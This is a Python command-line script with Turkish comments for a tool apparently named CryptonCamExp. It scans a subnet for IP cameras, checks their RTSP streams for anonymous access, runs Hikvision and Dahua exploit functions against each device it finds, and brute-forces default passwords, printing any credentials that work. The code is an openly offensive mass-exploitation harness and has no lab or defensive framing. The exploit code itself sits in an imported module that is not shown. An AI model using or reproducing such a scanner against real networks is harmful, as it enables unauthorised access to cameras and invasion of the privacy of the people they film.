# -*- coding: utf-8 -*-
"""CryptonCamExp CLI test modu - aracin motorunu GUI olmadan calistirir."""
import sys
import threading
import crypton_cam_exp as c

# Windows konsolunda emoji/UTF-8 sorunlarina karsi
try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    sys.stderr.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass


def log(msg):
    print(f"[{__import__('time').strftime('%H:%M:%S')}] {msg}")


def test_device(ip, port, brand):
    https = (port == 443)
    # RTSP
    rt = c.rtsp_anon_access(ip)
    if rt == "anon_ok":
        log(f"⚠ {ip}:554 RTSP ANONIM ERISIM ACIK! (VLC: rtsp://{ip}:554/)")
    elif rt == "auth_required":
        log(f"ℹ {ip}:554 RTSP acik, sifreli.")
    # Exploitler
    for fn in (c.exploit_hikvision_2017_7921,
               c.exploit_hikvision_2021_36260,
               c.exploit_dahua_backdoor):
        r = fn(ip, port)
        if r:
            name, detail = r
            log(f"💥 {ip}:{port} → {name} EXPLOIT CALISTI!")
            print(f"    Detay: {detail[:150]}")
            return
    # Kaba kuvvet
    log(f"🔑 {ip}:{port} kaba kuvvet ({len(c.DEFAULT_CREDS)} deneme)...")
    for user, pwd in c.DEFAULT_CREDS:
        if c.try_basic_and_digest(ip, port, user, pwd, https=https):
            log(f"✅ {ip}:{port} GECERLI BULUNDU → {user} / {pwd}")
            return
    log(f"✖ {ip}:{port} varsayilan sifrelerden hicbiri tutmadi.")


def main():
    subnet = sys.argv[1] if len(sys.argv) > 1 else "10.0.8.0/24"
    ports = [80, 8080, 81, 443]
    timeout = 2.0
    log(f"=== CRYPTON CAM EXP - TARAMA: {subnet} ===")
    import ipaddress, queue
    net = ipaddress.ip_network(subnet, strict=False)
    hosts = list(net.hosts())
    log(f"{len(hosts)} IP taraniyor, portlar: {ports}")

    q = queue.Queue()
    found = []
    for ip in hosts:
        q.put(str(ip))

    def worker():
        while True:
            try:
                ip = q.get(timeout=2.0)
            except queue.Empty:
                break
            try:
                for port in ports:
                    if c.tcp_port_open(ip, port, timeout):
                        brand = c.detect_brand(ip, port, https=(port == 443))
                        log(f"📡 CIHAZ: {ip}:{port} ({brand})")
                        found.append((ip, port, brand))
            finally:
                q.task_done()

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(30)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()

    log(f"=== TARAMA BITTI: {len(found)} cihaz bulundu ===")
    for ip, port, brand in found:
        log(f"--- {ip}:{port} ({brand}) test ediliyor ---")
        test_device(ip, port, brand)
    log("=== BITTI ===")


if __name__ == "__main__":
    main()
